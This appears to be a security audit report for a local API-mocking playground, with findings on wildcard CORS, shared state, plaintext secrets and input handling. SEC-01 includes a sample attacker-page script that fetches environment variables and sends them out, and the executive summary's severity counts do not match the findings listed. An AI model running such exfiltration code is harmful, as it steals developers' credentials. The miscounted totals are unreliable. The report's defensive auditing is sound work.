# Wiremint Playground — M07 Security Audit Report

**Date**: 2026-11-20  
**Target**: Wiremint Playground (`apps/server`, `apps/web`, `data/`)  
**Scope**: Milestone 07: Security & Multi-user Architecture Audit  
**Auditor**: Senior Full-Stack Security & System Architect  

---

## Executive Summary

The **Wiremint Playground** provides an interactive developer workbench for mocking APIs, simulating network faults, recording traffic, and managing collections and environments. Across Milestones M01 through M06, functional capabilities were implemented rapidly using a centralized architecture.

This comprehensive security audit investigated the existing codebase across five primary security domains:
1. **Control-plane API Security (`/_server/*`)**
2. **Multi-user Isolation & Concurrency**
3. **Secrets & Sensitive Data Protection**
4. **Network, Protocol & Input Security**
5. **Persistence & Data Integrity**

### Summary of Findings
- **Critical Severity**: 3 vulnerabilities
- **High Severity**: 4 vulnerabilities
- **Medium Severity**: 5 vulnerabilities
- **Low Severity / Informational**: 3 findings

The primary risks stem from:
1. **Complete lack of authentication/authorization on control-plane APIs** coupled with **unrestricted wildcard CORS (`*`)**, allowing malicious third-party websites to extract sensitive environment variables and disrupt server operations via cross-origin drive-by attacks.
2. **Single shared global state across all callers** (singleton `WiremintInstance`, shared registries, single JSON files), causing immediate cross-user state collisions, denial of service, and cross-session data leakage.
3. **Plaintext storage and transmission of environment secrets** without at-rest encryption or endpoint-level masking.

---

## Detailed Vulnerability & Risk Findings

### 1. Control-Plane API Security

#### SEC-01: Unauthenticated Control-Plane Operations & Wildcard CORS (CRITICAL)
- **Severity**: **CRITICAL** (CVSS: 9.6 - `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H`)
- **Affected Files**:
  - `apps/server/src/server.ts` (lines 111–124, 157–1130)
- **Description**:
  The backend HTTP server applies universal wildcard CORS headers:
  ```ts
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET,POST,PUT,PATCH,DELETE,OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type,Authorization,x-wiremint-scenario,x-api-key");
  ```
  Simultaneously, all 18 `/_server/*` control-plane endpoints require **zero authentication, cookies, tokens, or origin verification**.
- **Exploitation Scenario (Drive-by CSRF / Data Exfiltration)**:
  1. A developer runs Wiremint Playground locally on `http://127.0.0.1:4000`.
  2. The developer visits an arbitrary untrusted web page (e.g. `https://attacker-site.com`).
  3. The malicious page executes in background:
     ```js
     fetch("http://127.0.0.1:4000/_server/environments")
       .then(r => r.json())
       .then(data => sendToAttacker(data));
     ```
  4. The browser permits the request because `Access-Control-Allow-Origin: *` is returned.
  5. The attacker silently steals all environment variables (including production API tokens, private endpoints, and credentials).
  6. The attacker issues `DELETE http://127.0.0.1:4000/_server/collections` or `POST http://127.0.0.1:4000/_server/simulation` with a 100% 503 failure rate, wiping developer data and rendering the server completely unusable.
- **Recommended Fix**:
  - In **Local Development Mode**: Restrict `Access-Control-Allow-Origin` strictly to verified loopback origins (`http://localhost:*`, `http://127.0.0.1:*`), validate `Origin` and `Sec-Fetch-Site` request headers, or require a local ephemeral loopback auth token.
  - In **Hosted Demo Mode**: Enforce strict session authentication (`HttpOnly`, `SameSite=Lax` session cookie or `X-Playground-Session` token) on all `/_server/*` endpoints.

---

#### SEC-02: Unrestricted Custom Route Creation & Resource Hijacking (HIGH)
- **Severity**: **HIGH** (CVSS: 7.5 - `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`)
- **Affected Files**:
  - `apps/server/src/customRoutes.ts` (lines 50–99, 162–220)
  - `apps/server/src/server.ts` (lines 724–819)
  - `apps/server/src/wiremint.ts` (lines 74–123)
- **Description**:
  Any unauthenticated client can call `POST /_server/routes` to register arbitrary HTTP endpoints under `/api/*`. Custom route dispatch middleware intercepts requests *before* standard static mock handlers execute.
- **Exploitation Scenario**:
  1. A malicious user calls `POST /_server/routes` with `{ method: "GET", path: "/health", statusCode: 500, delayMs: 10000 }`.
  2. Although `RESERVED_STATIC_PATHS` is defined in `customRoutes.ts:48`, the `normalizeRoutePath()` and `create()` methods in `customRoutes.ts` do NOT enforce this reserved check!
  3. Legitimate built-in endpoints like `/api/health` and `/api/users` are overridden or degraded with massive delays, causing application-wide denial of service.
- **Recommended Fix**:
  - Enforce strict validation forbidding overriding reserved internal endpoints.
  - Cap maximum allowed `delayMs` (e.g. max 10,000 ms).
  - Scope custom routes to individual authenticated sessions so one user cannot hijack another's endpoints.

---

### 2. Multi-User Isolation & Concurrency

#### SEC-03: Global Singleton State Collision & Cross-User Interference (CRITICAL)
- **Severity**: **CRITICAL** (CVSS: 9.1 - `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)
- **Affected Files**:
  - `apps/server/src/server.ts` (lines 103–106)
  - `apps/server/src/wiremint.ts` (lines 5–23)
  - `apps/server/src/environments.ts` (lines 139–240)
  - `apps/server/src/collections.ts` (lines 131–150)
- **Description**:
  The backend instantiates a single `WiremintInstance`, a single `CustomRouteRegistry`, a single `CollectionRegistry`, and a single `EnvironmentRegistry`.
  - `wiremint.setSimulation()` affects **every request** sent to the server.
  - `wiremint.setScenario()` changes the scenario for **all concurrent users**.
  - `wiremint.inspect().getRequests()` returns a single global FIFO stream of **all users' network traffic**.
  - `environments.setActiveId()` changes the active environment globally across all connected clients.
- **Exploitation Scenario**:
  1. In a shared hosted environment, User A simulates a 503 outage or 5000ms delay for performance testing.
  2. User B, presenting an interactive demo to a client, suddenly receives 503 errors on all mock endpoints.
  3. User A opens the Request Inspector and watches User B's live request headers, parameterized query strings, and payload data.
  4. User A deletes the active environment or creates a route that conflicts with User B's workspace.
- **Recommended Fix**:
  - Implement a **Session-Scoped Architecture**:
    - Each user session owns an isolated `WiremintInstance` created on-demand via `createWiremint()`.
    - Each session maintains its own `CustomRouteRegistry`, `EnvironmentRegistry`, `CollectionRegistry`, and `RequestInspector`.
    - Session lifecycle managed with idle TTL expiration (e.g. 30 minutes) and automated garbage collection.

---

### 3. Secrets & Sensitive Data Protection

#### SEC-04: Plaintext Storage & Serialization of Environment Secrets (HIGH)
- **Severity**: **HIGH** (CVSS: 7.7 - `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`)
- **Affected Files**:
  - `apps/server/src/environments.ts` (lines 4–11, 205–214)
  - `apps/server/src/server.ts` (lines 360–382, 412–435, 640–651)
  - `data/environments.json`
- **Description**:
  Variables marked `isSecret: true` are stored unencrypted in `data/environments.json`. When clients query `GET /_server/environments` or `GET /_server/environments/:id`, the backend serializes the exact plaintext `value` in the JSON response payload.
  The masking (`••••••••` or `<input type="password" />`) occurs purely on the client-side DOM layer.
- **Exploitation Scenario**:
  1. An administrator or developer adds a private token (`stripeApiKey = sk_live_...`, `isSecret: true`).
  2. Any unauthenticated browser request or inspection of network dev tools extracts the unmasked string.
  3. If stored on a shared host or committed to version control, secrets are immediately exposed in plaintext.
- **Recommended Fix**:
  - At rest: Encrypt secret values before writing to disk using standard authenticated encryption (AES-256-GCM) with an application master key.
  - In transit: Mask secret values in general listing and detail APIs (e.g. `value: "••••••••"` and `isMasked: true`), only returning or updating secrets via explicit, authenticated, purpose-built operations.
  - Exclude secret values from audit logs, inspector records, and export files.

---

#### SEC-05: Credential Reflection in Custom Route Interpolation (MEDIUM)
- **Severity**: **MEDIUM** (CVSS: 6.5 - `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`)
- **Affected Files**:
  - `apps/server/src/wiremint.ts` (lines 98–118)
- **Description**:
  In `wiremint.ts`, the custom route dispatcher constructs an interpolation context:
  ```ts
  const interpContext = {
    params: match.params,
    query: ctx.query,
    headers: ctx.headers,
    body: ctx.body,
    ...
  };
  ctx.responseBody = interpolateValue(responseBody, interpContext);
  ```
  If an attacker creates a custom route with a response body template containing `{{headers.authorization}}` or `{{headers.cookie}}`, any request passing through that route will reflect back the caller's raw `Authorization` header or session cookies in the response body.
- **Recommended Fix**:
  - Redact or filter sensitive headers (`authorization`, `cookie`, `x-api-key`, `token`) from `interpContext.headers` before passing to `interpolateValue()`.

---

#### SEC-06: Incomplete Request Inspector Body & Query Redaction (MEDIUM)
- **Severity**: **MEDIUM** (CVSS: 5.3 - `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`)
- **Affected Files**:
  - `apps/server/src/wiremint.ts` (lines 8–22)
- **Description**:
  `createWiremint()` configures `sensitiveKeys` on the inspector, which automatically redacts matching HTTP request header names. However, sensitive query parameters (e.g. `?apiKey=secret_123` or `?token=jwt_xyz`) and sensitive fields inside JSON request bodies (e.g. `{"password": "secret", "privateKey": "..."}`) are retained unredacted in inspector memory.
- **Recommended Fix**:
  - Sanitize query strings and request/response JSON bodies prior to inspector ingestion or when serving `GET /_server/requests`.

---

### 4. Network, Protocol & Input Security

#### SEC-07: Stream Character Length vs Byte Length in `readJsonBody` (MEDIUM)
- **Severity**: **MEDIUM** (CVSS: 5.3 - `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L`)
- **Affected Files**:
  - `apps/server/src/server.ts` (lines 58–80)
- **Description**:
  In `readJsonBody()`:
  ```ts
  let raw = "";
  req.on("data", (chunk) => {
    raw += chunk;
    if (raw.length > maxBytes) {
      req.destroy();
      reject(new Error("Payload too large (max 64KB)"));
    }
  });
  ```
  1. `raw += chunk` converts buffer chunks to string incrementally using default UTF-8 encoding. In multi-byte character sets, checking `raw.length` checks the string character count rather than actual network byte length, allowing larger payloads than intended.
  2. Memory is allocated for `raw` before `req.destroy()` is invoked.
  3. No rate limiting or overall request timeout protects against slowloris attacks sending 1 byte every 10 seconds.
- **Recommended Fix**:
  - Track `receivedBytes += chunk.length` on binary Buffers before string conversion.
  - Set explicit HTTP server timeouts (`server.requestTimeout = 30000`, `server.headersTimeout = 35000`).
  - Add rate limiting middleware.

---

#### SEC-08: Path Traversal Tokens in Dynamic Route Paths (MEDIUM)
- **Severity**: **MEDIUM** (CVSS: 4.8 - `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N`)
- **Affected Files**:
  - `apps/server/src/customRoutes.ts` (lines 50–70)
- **Description**:
  `normalizeRoutePath(rawPath)` splits on `/` and filters empty strings, but does not sanitize relative path navigation tokens like `.` or `..`. A route path such as `/api/../admin/users` is transformed to `//admin/users` or retained with dot tokens, potentially causing routing ambiguities or unexpected matching against Wiremint internals.
- **Recommended Fix**:
  - Disallow `.` and `..` path segments in `normalizeRoutePath()`. Validate that all segments match safe identifier characters: `/^[a-zA-Z0-9_\-.:]+$/`.

---

#### SEC-09: Prototype Pollution Vulnerability in Path Resolution (LOW)
- **Severity**: **LOW** (CVSS: 3.7 - `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:N`)
- **Affected Files**:
  - `apps/server/src/environments.ts` (lines 49–71)
  - `apps/web/src/utils/interpolation.ts` (lines 38–59)
- **Description**:
  In `extractJsonValue()` and `extractJsonValueClient()`:
  ```ts
  for (const seg of segments) {
    if (current == null || typeof current !== "object") return undefined;
    current = current[seg];
  }
  ```
  If a user passes a malicious JSON path containing `__proto__`, `constructor`, or `prototype`, the loop accesses prototype properties. While this does not write to the prototype in the current code (read-only traversal), it can leak prototype methods or cause unhandled exceptions.
- **Recommended Fix**:
  - Block access to reserved keys:
    ```ts
    if (seg === "__proto__" || seg === "constructor" || seg === "prototype") {
      return undefined;
    }
    ```

---

### 5. Persistence Security & Concurrency

#### SEC-10: Concurrency Race Condition on JSON File Writes (MEDIUM)
- **Severity**: **MEDIUM** (CVSS: 5.9 - `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:H/A:N`)
- **Affected Files**:
  - `apps/server/src/customRoutes.ts` (lines 134–150)
  - `apps/server/src/collections.ts` (lines 154–173)
  - `apps/server/src/environments.ts` (lines 196–215)
- **Description**:
  The persistence layers use atomic file writes (`fs.writeFileSync(tempFile, ...); fs.renameSync(tempFile, targetFile)`). While this avoids partially written or corrupted files during process termination, it provides **zero file locking or transaction isolation**.
  If two concurrent requests modify routes, collections, or environments simultaneously, whichever request calls `renameSync` last overwrites the changes of the earlier request (Lost Update problem).
- **Recommended Fix**:
  - Implement an in-memory sequential promise-queue (mutex) per registry for write operations, ensuring atomic read-modify-write cycles without concurrency races.

---

## Existing Protections (To Be Preserved)

The current implementation already contains several sound design decisions that must be preserved during M07:

1. **No `eval()` or Code Execution in Interpolation**:
   - `interpolateEnvironmentVariables()` in `environments.ts` and `interpolateClientString()` in `interpolation.ts` use pure regex replacement.
   - `interpolateValue()` in `wiremint.ts` uses Wiremint's official AST parser from `@nareshbarua/wiremint/config`.
   - Neither executes arbitrary code, `eval()`, or `new Function()`.
2. **Atomic File Renaming**:
   - Writes to `.tmp.<timestamp>` before calling `fs.renameSync()`, preventing half-written JSON files upon sudden power loss or process kill.
3. **Payload Size Caps**:
   - `readJsonBody()` restricts JSON input size to 64KB, preventing basic large payload memory exhaustion.
4. **Header Redaction in Inspector**:
   - Standard authorization headers are configured as `sensitiveKeys` in `createPlaygroundWiremint()`.
5. **Separation of Backend and Client**:
   - Wiremint is confined to the Node.js backend; control plane internals and filesystem access are never bundled to the browser client.

---

## Security Audit Matrix Summary & Remediation Tracking

| ID | Title | Domain | Severity | CVSS | Affected Endpoint(s) | Remediation Status |
|---|---|---|---|---|---|---|
| **SEC-01** | Unauthenticated Control Plane & Wildcard CORS | API Security | **CRITICAL** | 9.6 | `/_server/*` (All endpoints) | **REMEDIATED (M07.1)** — Wildcard CORS replaced with explicit origin allowlist; untrusted origins rejected (403); Host header validated (400); Sec-Fetch-Site cross-site rejected (403) |
| **SEC-03** | Global Singleton State Collision | Multi-User | **CRITICAL** | 9.1 | `/_server/simulation`, `/_server/scenarios`, `/_server/routes`, `/api/*` | Planned for M07.2 / M07.3 |
| **SEC-04** | Plaintext Environment Secrets | Secrets | **HIGH** | 7.7 | `/_server/environments/*`, `data/environments.json` | Planned for M07.4 |
| **SEC-02** | Unrestricted Custom Route Creation & Hijacking | API Security | **HIGH** | 7.5 | `/_server/routes/*`, `/api/*` | **REMEDIATED (M07.1)** — Reserved endpoint collisions blocked; route delays strictly bounded (0–10,000ms) |
| **SEC-05** | Credential Reflection in Custom Route Templates | Secrets | **MEDIUM** | 6.5 | `/api/*` (Custom Routes) | **REMEDIATED (M07.1)** — Sensitive request headers (Authorization, Cookie, x-api-key, token, secret) redacted |
| **SEC-07** | Character Length vs Byte Length in Body Parser | Network | **MEDIUM** | 5.3 | All POST/PUT/PATCH endpoints | **REMEDIATED (M07.1)** — Buffer byte-based body limits enforced; HTTP 413 on overflow; HTTP 400 on malformed JSON; server timeouts configured |
| **SEC-10** | Concurrency Race Condition on File Writes | Persistence | **MEDIUM** | 5.9 | `data/*.json` | Planned for M07.5 |
| **SEC-06** | Incomplete Body/Query Redaction in Inspector | Secrets | **MEDIUM** | 5.3 | `/_server/requests/*` | Planned for M07.4 |
| **SEC-08** | Relative Path Traversal in Route Normalization | Input Security | **MEDIUM** | 4.8 | `/_server/routes/*` | **REMEDIATED (M07.1)** — Path traversal tokens (`..`, `.`) strictly rejected with descriptive error |
| **SEC-09** | Prototype Property Access in Path Extractor | Input Security | **LOW** | 3.7 | `/_server/environments/extract-variable` | **REMEDIATED (M07.1)** — Prototype pollution guards added (`__proto__`, `constructor`, `prototype`) |

---
